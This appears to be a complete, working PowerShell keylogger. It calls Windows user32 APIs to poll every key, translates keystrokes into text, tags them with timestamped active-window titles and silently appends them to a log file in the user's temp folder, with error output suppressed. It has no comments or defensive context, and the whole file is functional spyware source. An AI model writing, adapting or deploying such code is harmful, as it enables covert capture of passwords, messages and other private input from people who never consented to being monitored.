$ErrorActionPreference = 'SilentlyContinue'
Add-Type -AssemblyName System.Windows.Forms
Add-Type -Namespace W -Name K -MemberDefinition @'
[DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vk);
[DllImport("user32.dll")] public static extern uint MapVirtualKey(uint c, uint t);
[DllImport("user32.dll")] public static extern int GetKeyboardState(byte[] s);
[DllImport("user32.dll")] public static extern int ToUnicode(uint vk, uint sc, byte[] st, System.Text.StringBuilder sb, int n, uint f);
[DllImport("user32.dll")] public static extern IntPtr GetForegroundWindow();
[DllImport("user32.dll", CharSet=CharSet.Unicode)] public static extern int GetWindowText(IntPtr h, System.Text.StringBuilder s, int n);
'@

$log = $env:KLOG
if (-not $log) { $log = Join-Path $env:TEMP 'k.log' }

$buf = New-Object System.Text.StringBuilder
$prev = New-Object 'bool[]' 256
$lastTitle = ''
$tick = 0
$st = New-Object byte[] 256
$sb = New-Object System.Text.StringBuilder 8

function Flush {
  if ($buf.Length -gt 0) {
    [IO.File]::AppendAllText($log, $buf.ToString(), [Text.Encoding]::UTF8)
    [void]$buf.Clear()
  }
}

$tok = @{ 8='[BKSP]'; 9='[TAB]'; 13="`r`n"; 20='[CAPS]'; 27='[ESC]'; 33='[PGUP]'; 34='[PGDN]';
  35='[END]'; 36='[HOME]'; 37='[LEFT]'; 38='[UP]'; 39='[RIGHT]'; 40='[DOWN]'; 44='[PRTSC]';
  45='[INS]'; 46='[DEL]'; 91='[WIN]'; 93='[MENU]'; 144='[NUMLK]'; 145='[SCRLK]';
  160='[SHIFT]'; 161='[SHIFT]'; 162='[CTRL]'; 163='[CTRL]'; 164='[ALT]'; 165='[ALT]' }

while ($true) {
  $h = [W.K]::GetForegroundWindow()
  $t = New-Object System.Text.StringBuilder 512
  [void][W.K]::GetWindowText($h, $t, 512)
  $title = $t.ToString()
  if ($title.Length -gt 0 -and $title -ne $lastTitle) {
    $lastTitle = $title
    [void]$buf.Append("`r`n=== " + (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + " | " + $title + " ===`r`n")
    Flush
  }

  [void][W.K]::GetKeyboardState($st)

  for ($vk = 8; $vk -le 254; $vk++) {
    $down = (([W.K]::GetAsyncKeyState($vk)) -band 0x8000) -ne 0
    if ($down -and -not $prev[$vk]) {
      if ($tok.ContainsKey($vk)) { [void]$buf.Append($tok[$vk]) }
      else {
        $sc = [W.K]::MapVirtualKey([uint32]$vk, 0)
        [void]$sb.Clear()
        if ([W.K]::ToUnicode([uint32]$vk, $sc, $st, $sb, 8, 0) -gt 0) {
          $ch = $sb.ToString()
          if ($ch -match '^[\x20-\x7E\r\n\t]+$') { [void]$buf.Append($ch) }
        }
      }
    }
    $prev[$vk] = $down
  }

  $tick++
  if ($tick % 20 -eq 0) { Flush }
  Start-Sleep -Milliseconds 12
}